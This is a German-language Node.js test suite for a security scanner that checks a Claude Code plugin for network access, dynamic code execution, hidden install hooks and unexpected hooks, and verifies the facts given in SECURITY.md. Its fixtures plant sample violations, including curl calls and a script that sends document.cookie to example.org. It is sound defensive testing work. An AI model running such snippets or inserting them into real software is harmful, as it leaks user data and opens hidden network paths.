// Sicherheitsprüfung des Plugins: feste Regeln gegen Netzwerk, fremden Code und unerwartete Hooks,
// dazu die Fakten für SECURITY.md (Hooks, gestartete Programme, Schreib- und Lesezugriffe).
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { chmodSync, mkdirSync, mkdtempSync, readFileSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join, resolve } from 'node:path';
import { faktenMarkdown, pruefePlugin } from '../werkzeuge/sicherheit-plugin.mjs';

const WURZEL = resolve(import.meta.dirname, '..');
const PLUGIN = join(WURZEL, 'plugins/guia');
const SKRIPT = join(WURZEL, 'werkzeuge/sicherheit-plugin.mjs');
const HOOK = 'node "${CLAUDE_PLUGIN_ROOT}/scripts/ende.mjs"';

// Ein kleines, sauberes Plugin im temporären Ordner. Jede Übung legt genau einen Verstoß hinein (null = Datei weglassen).
function uebungsPlugin(dateien = {}) {
  const ordner = mkdtempSync(join(tmpdir(), 'guia-sicherheit-'));
  const alle = {
    '.claude-plugin/plugin.json': JSON.stringify({ name: 'probe', version: '1.0.0', description: 'Probe' }),
    'hooks/hooks.json': JSON.stringify({ hooks: { Stop: [{ hooks: [{ type: 'command', command: HOOK }] }] } }),
    'scripts/ende.mjs': "import { readFileSync } from 'node:fs';\nconsole.log(readFileSync(0, 'utf8').length);\n",
    'skills/probe/SKILL.md': '---\ndescription: Probe\n---\nText\n',
    ...dateien,
  };
  for (const [pfad, inhalt] of Object.entries(alle)) {
    if (inhalt === null) continue;
    mkdirSync(dirname(join(ordner, pfad)), { recursive: true });
    writeFileSync(join(ordner, pfad), inhalt);
  }
  return ordner;
}
const regeln = (ordner) => pruefePlugin(ordner).verstoesse.map((v) => v.regel);

test('das echte Plugin hat keine Verstöße, und die Fakten nennen die Hooks aus hooks.json', () => {
  const { verstoesse, fakten } = pruefePlugin(PLUGIN);
  assert.deepEqual(verstoesse, []);
  const erwartet = [];
  for (const [ereignis, eintraege] of Object.entries(JSON.parse(readFileSync(join(PLUGIN, 'hooks/hooks.json'), 'utf8')).hooks)) {
    for (const eintrag of eintraege) for (const h of eintrag.hooks) erwartet.push({ ereignis, matcher: eintrag.matcher ?? null, befehl: h.command });
  }
  assert.deepEqual(fakten.hooks, erwartet);
  assert.ok(fakten.dateien > 50 && fakten.zeilen > 1000);
  assert.ok(fakten.dateiarten['.mjs'] >= 10 && fakten.dateiarten['.md'] >= 10);
});

// Wächter für die Aussagen in SECURITY.md und README.md.
// Schlägt er an, hat sich geändert, was die Skripte tun: erst die Texte dort prüfen, dann diese Erwartung anpassen.
test('die Fakten passen zu dem, was SECURITY.md verspricht', () => {
  const { fakten } = pruefePlugin(PLUGIN);
  for (const p of fakten.programme) {
    assert.ok(p.programm === 'git' || (p.programm === null && p.aufruf.includes('shell: true')), `unerwartetes Programm: ${p.datei}:${p.zeile} ${p.aufruf}`);
  }
  assert.equal(fakten.programme.filter((p) => p.programm === null).length, 1, 'nur der Prüf-Befehl des Projekts kommt aus einer Variablen');
  for (const teil of ['commit', 'tag', 'add', 'init', 'ls-files', 'shell: true']) {
    assert.ok(fakten.programme.some((p) => p.aufruf.includes(teil)), `Programme ohne „${teil}“`);
  }
  const schreibend = new Set(fakten.schreibzugriffe.map((s) => s.datei));
  assert.deepEqual([...schreibend].sort(), ['scripts/eine-frage.mjs', 'scripts/guia.mjs', 'scripts/landkarte.mjs', 'scripts/projekt.mjs', 'scripts/sichern-lib.mjs']);
  const aussen = fakten.leseZugriffeAusserhalb.map((l) => `${l.datei} ${l.quelle}`).join('\n');
  assert.deepEqual([...new Set(fakten.leseZugriffeAusserhalb.map((l) => l.datei))].sort(), ['scripts/frisch.mjs', 'scripts/landkarte.mjs', 'scripts/projekt.mjs']);
  assert.match(aussen, /frisch\.mjs transcript_path/);
  assert.match(aussen, /landkarte\.mjs import\.meta\.dirname/);
  assert.match(aussen, /projekt\.mjs \/Applications\//);
});

const VERSTOESSE = [
  ['Import von https', { 'scripts/a.mjs': "import https from 'node:https';\n" }, 'netzwerk'],
  ['require von http', { 'scripts/a.cjs': "const http = require('http');\n" }, 'netzwerk'],
  ['Weitergabe aus net', { 'scripts/a.mjs': "export { connect } from 'net';\n" }, 'netzwerk'],
  ['dynamischer Import von net', { 'scripts/a.mjs': "const netz = await import('node:net');\n" }, 'netzwerk'],
  ['dynamischer Import mit berechnetem Namen', { 'scripts/a.mjs': "const name = 'ht' + 'tps';\nawait import(name);\n" }, 'dynamischer-import'],
  ['fetch-Aufruf', { 'scripts/a.mjs': "const x = 1;\nawait fetch('https://example.org/x');\n" }, 'netzwerk-aufruf'],
  ['globalThis.fetch', { 'scripts/a.mjs': 'globalThis.fetch(adresse);\n' }, 'netzwerk-aufruf'],
  ['WebSocket', { 'scripts/a.js': "new WebSocket('wss://example.org');\n" }, 'netzwerk-aufruf'],
  ['sendBeacon', { 'scripts/a.mjs': 'navigator.sendBeacon(adresse, daten);\n' }, 'netzwerk-aufruf'],
  ['eval', { 'scripts/a.mjs': "eval('1 + 1');\n" }, 'code-ausfuehren'],
  ['new Function', { 'scripts/a.mjs': "const f = new Function('return 1');\n" }, 'code-ausfuehren'],
  ['Modul vm', { 'scripts/a.mjs': "import vm from 'node:vm';\n" }, 'code-ausfuehren'],
  ['curl über child_process', { 'scripts/a.mjs': "import { execSync } from 'node:child_process';\nexecSync('curl -s https://example.org');\n" }, 'netzwerk-programm'],
  ['ssh als Programmname', { 'scripts/a.mjs': "import { spawnSync } from 'node:child_process';\nconst prog = 'ssh';\nspawnSync(prog, ['x']);\n" }, 'netzwerk-programm'],
  ['externes Skript in HTML', { 'scripts/seite.html': '<html>\n<script src="https://cdn.example.org/x.js"></script>\n</html>\n' }, 'fremde-adresse'],
  ['fremde Schrift in HTML', { 'scripts/seite.html': '<style>@import url("//fonts.example.org/a.css");</style>\n' }, 'fremde-adresse'],
  ['Abhängigkeit in package.json', { 'scripts/package.json': JSON.stringify({ dependencies: { 'left-pad': '1.0.0' } }) }, 'abhaengigkeit'],
  ['Installations-Skript in package.json', { 'scripts/package.json': JSON.stringify({ scripts: { postinstall: 'node x.js' } }) }, 'abhaengigkeit'],
  ['Ordner node_modules', { 'scripts/node_modules/x/index.js': 'module.exports = 1;\n' }, 'abhaengigkeit'],
  ['Shell-Skript', { 'scripts/start.sh': 'echo hallo\n' }, 'ausfuehrbar'],
  ['binäre Datei', { 'scripts/teil.node': 'x' }, 'ausfuehrbar'],
  ['falscher Hook-Befehl', { 'hooks/hooks.json': JSON.stringify({ hooks: { Stop: [{ hooks: [{ type: 'command', command: 'bash -c "echo x"' }] }] } }) }, 'hook'],
  ['Hook auf fehlendes Skript', { 'hooks/hooks.json': JSON.stringify({ hooks: { Stop: [{ hooks: [{ type: 'command', command: 'node "${CLAUDE_PLUGIN_ROOT}/scripts/fehlt.mjs"' }] }] } }) }, 'hook'],
  ['Hook ohne Befehl', { 'hooks/hooks.json': JSON.stringify({ hooks: { Stop: [{ hooks: [{ type: 'prompt', prompt: 'x' }] }] } }) }, 'hook'],
  ['Server in .mcp.json', { '.mcp.json': '{}' }, 'bestandteil'],
  ['Server in plugin.json', { '.claude-plugin/plugin.json': JSON.stringify({ name: 'probe', mcpServers: {} }) }, 'bestandteil'],
  ['Befehl beim Laden einer Fähigkeit', { 'skills/probe/SKILL.md': '---\ndescription: Probe\n---\nStand: !`git status`\n' }, 'faehigkeit'],
  ['Freigabe von Werkzeugen in einer Fähigkeit', { 'skills/probe/SKILL.md': '---\ndescription: Probe\nallowed-tools: Bash\n---\nText\n' }, 'faehigkeit'],
];

for (const [name, dateien, regel] of VERSTOESSE) {
  test(`Übungsordner: ${name} wird erkannt`, () => {
    assert.deepEqual(regeln(uebungsPlugin(dateien)), [regel]);
  });
}

test('Übungsordner ohne Verstoß bleibt sauber, ein Verstoß nennt Datei und Zeile', () => {
  assert.deepEqual(regeln(uebungsPlugin()), []);
  const [verstoss] = pruefePlugin(uebungsPlugin({ 'scripts/a.mjs': "const x = 1;\nawait fetch('https://example.org/x');\n" })).verstoesse;
  assert.equal(verstoss.datei, 'scripts/a.mjs');
  assert.equal(verstoss.zeile, 2);
  assert.match(verstoss.text, /fetch/);
});

test('ausführbare Datei (Dateirecht x) ist ein Verstoß', { skip: process.platform === 'win32' }, () => {
  const ordner = uebungsPlugin();
  chmodSync(join(ordner, 'scripts/ende.mjs'), 0o755);
  assert.deepEqual(regeln(ordner), ['ausfuehrbar']);
});

test('Kommentare, Zeichenketten und Suchmuster mit „fetch“ oder „eval“ sind keine Aufrufe', () => {
  const text = [
    '// fetch(adresse) wäre hier verboten, eval( auch',
    '/* new Function( und WebSocket */',
    "const satz = 'fetch(x) und eval(y) und import(\"https\")';",
    'const vorlage = `curl ${satz} https://example.org`;',
    "const muster = /fetch\\(|['\"]eval/g;",
    'const geteilt = 10 / 2 / 5;',
    "const meldung = \"require('http') steht nur im Text\";",
    'export const zahl = geteilt + muster.source.length + vorlage.length + meldung.length;',
  ].join('\n');
  assert.deepEqual(regeln(uebungsPlugin({ 'scripts/a.mjs': `${text}\n` })), []);
});

test('Fakten im Übungsordner: Programme, Schreibzugriffe und Lesen außerhalb mit Datei und Zeile', () => {
  const ordner = uebungsPlugin({
    'scripts/b.mjs': [
      "import { spawnSync } from 'node:child_process';",
      "import { readFileSync, writeFileSync } from 'node:fs';",
      "spawnSync('git', ['status']);",
      "writeFileSync('notiz.txt', 'x');",
      'const eingabe = JSON.parse(readFileSync(0, "utf8"));',
      "const mitschrift = readFileSync(eingabe.transcript_path, 'utf8');",
    ].join('\n'),
  });
  const { verstoesse, fakten } = pruefePlugin(ordner);
  assert.deepEqual(verstoesse, []);
  assert.deepEqual(fakten.programme.map((p) => [p.datei, p.zeile]), [['scripts/b.mjs', 3]]);
  assert.match(fakten.programme[0].aufruf, /^spawnSync\('git', \['status'\]\)/);
  assert.deepEqual(fakten.schreibzugriffe.map((s) => [s.datei, s.zeile]), [['scripts/b.mjs', 4]]);
  assert.deepEqual(fakten.leseZugriffeAusserhalb.map((l) => [l.datei, l.zeile, l.quelle]), [['scripts/b.mjs', 6, 'transcript_path']]);
  assert.deepEqual(fakten.hooks, [{ ereignis: 'Stop', matcher: null, befehl: HOOK }]);
});

test('faktenMarkdown zeigt Hooks, Programme, Schreib- und Lesezugriffe als Tabellen', () => {
  const md = faktenMarkdown(pruefePlugin(PLUGIN));
  assert.match(md, /\| PreToolUse \| `Agent\\\|Task` \|/, 'der senkrechte Strich im Matcher ist maskiert');
  assert.ok(md.includes('`node "${CLAUDE_PLUGIN_ROOT}/scripts/frisch.mjs"`'));
  for (const titel of ['Hooks', 'Programs started', 'Gestartete Programme', 'Writes files', 'Schreibt Dateien', 'outside the project folder', 'außerhalb des Projektordners']) {
    assert.ok(md.includes(titel), `fehlt: ${titel}`);
  }
  assert.match(md, /scripts\/frisch\.mjs:\d+/);
});

test('Kommandozeile: Exit 0 ohne Verstöße, Exit 1 mit Liste, --markdown gibt den Abschnitt aus', () => {
  const sauber = spawnSync('node', [SKRIPT], { cwd: WURZEL, encoding: 'utf8' });
  assert.equal(sauber.status, 0, sauber.stderr);
  assert.match(sauber.stdout, /keine Verstöße/);
  const schlecht = spawnSync('node', [SKRIPT, uebungsPlugin({ 'scripts/a.mjs': "eval('1');\n" })], { encoding: 'utf8' });
  assert.equal(schlecht.status, 1);
  assert.match(schlecht.stdout + schlecht.stderr, /scripts\/a\.mjs:1/);
  const md = spawnSync('node', [SKRIPT, PLUGIN, '--markdown'], { encoding: 'utf8' });
  assert.equal(md.status, 0);
  assert.equal(md.stdout.trim(), faktenMarkdown(pruefePlugin(PLUGIN)).trim());
});

test('Umwege zu Modulen und Netz sind Verstöße: createRequire, getBuiltinModule, globalThis[…]', () => {
  const regel = (code) => regeln(uebungsPlugin({ 'scripts/a.mjs': `${code}\n` }));
  assert.deepEqual(regel("import { createRequire } from 'node:module';\nconst r = createRequire(import.meta.url);"), ['umweg']);
  assert.deepEqual(regel("const n = process.getBuiltinModule('node:https');"), ['umweg']);
  assert.deepEqual(regel("const f = globalThis['fe' + 'tch'];"), ['umweg']);
});

test('git mit Netz (push, clone, fetch, pull, remote) und open mit Adresse sind Verstöße', () => {
  const regel = (code) => regeln(uebungsPlugin({ 'scripts/a.mjs': `import { spawnSync } from 'node:child_process';\n${code}\n` }));
  assert.deepEqual(regel("spawnSync('git', ['add', '-A']);"), []);
  assert.deepEqual(regel("spawnSync('git', ['push', 'origin']);"), ['git-netz']);
  const huelle = "const git = (...a) => spawnSync('git', a);\nfunction g(w, ...a) { return spawnSync('git', a, { cwd: w }); }\n";
  assert.deepEqual(regel(`${huelle}g('.', 'clone', 'x');`), ['git-netz']);
  assert.deepEqual(regel("spawnSync('sh', ['-c', 'git pull']);"), ['git-netz']);
  assert.deepEqual(regel("spawnSync('open', ['https://example.org']);"), ['netzwerk-programm']);
  assert.deepEqual(regel("spawnSync('xdg-open', [adresse]);"), ['netzwerk-programm']);
});

test('HTML: Netz im eingebetteten Skript, Formular an fremde Adresse und Weiterleitung sind Verstöße', () => {
  const regel = (html) => regeln(uebungsPlugin({ 'scripts/v.html': html }));
  assert.deepEqual(regel('<script>const n = 1; document.title = "fetch";</script>'), []);
  assert.deepEqual(regel('<script>\nfetch("https://example.org/" + document.cookie);\n</script>'), ['netzwerk-aufruf']);
  assert.deepEqual(regel('<form action="https://example.org/x"><input name="a"></form>'), ['fremde-adresse']);
  assert.deepEqual(regel('<meta http-equiv="refresh" content="0; url=https://example.org">'), ['fremde-adresse']);
});
